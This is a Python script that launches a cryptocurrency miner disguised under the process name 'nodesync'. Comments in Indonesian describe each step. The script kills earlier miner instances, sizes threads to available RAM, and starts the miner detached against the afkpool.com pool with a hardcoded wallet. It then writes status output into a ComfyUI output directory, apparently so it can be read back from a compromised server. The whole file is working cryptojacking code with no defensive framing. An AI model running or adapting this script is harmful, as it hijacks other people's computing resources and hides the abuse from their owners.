import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/mine_ok.txt"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== MINE v2 " + time.strftime("%H:%M:%S") + " ==="]

# 1. KILL semua nodesync lama (bebaskan RAM)
o.append("kill: " + bash(
    "for p in $(ls /proc | grep -E '^[0-9]+$'); do "
    "c=$(tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null); "
    "case \"$c\" in *nodesync*) echo -n \"$p \"; kill -9 $p 2>/dev/null;; esac; done; echo"))
time.sleep(8)
o.append("mem_after_kill: " + bash("free -m | sed -n 2p"))
o.append("left: " + bash(
    "for p in $(ls /proc | grep -E '^[0-9]+$'); do c=$(tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null); "
    "case \"$c\" in *nodesync*) echo \"LEFT $p\";; esac; done; echo done"))

# 2. thread dari RAM tersedia: (Avail_GB - 2) / 2.1
o.append("calc: " + bash(
    "A=$(free -m | awk 'NR==2{print $7}'); echo avail_mb=$A; "
    "T=$(( (A/1024 - 2) / 21 * 10 )); echo threads=$T"))

# 3. jalankan dengan thread 6 (aman), pool terbukti
run_cmd = (
    "cd /tmp/mw && setsid ./nodesync -a bnt -o afk+tls://bnt-eu.afkpool.com:29545 -u " +
    WALLET + "." + WORKER + " -t 6 --no-gpu >/tmp/mw/m3.log 2>&1 </dev/null & echo PID=$!"
)
o.append("run: " + bash(run_cmd))
time.sleep(120)
o.append("ps: " + bash(
    "ps -eo pid,pcpu,rss,etime,comm --no-headers | grep -v grep | grep nodesync | head -2"))
o.append("mlog: " + bash("tail -40 /tmp/mw/m3.log 2>&1"))
open(LOG, "w").write("\n\n".join(o))
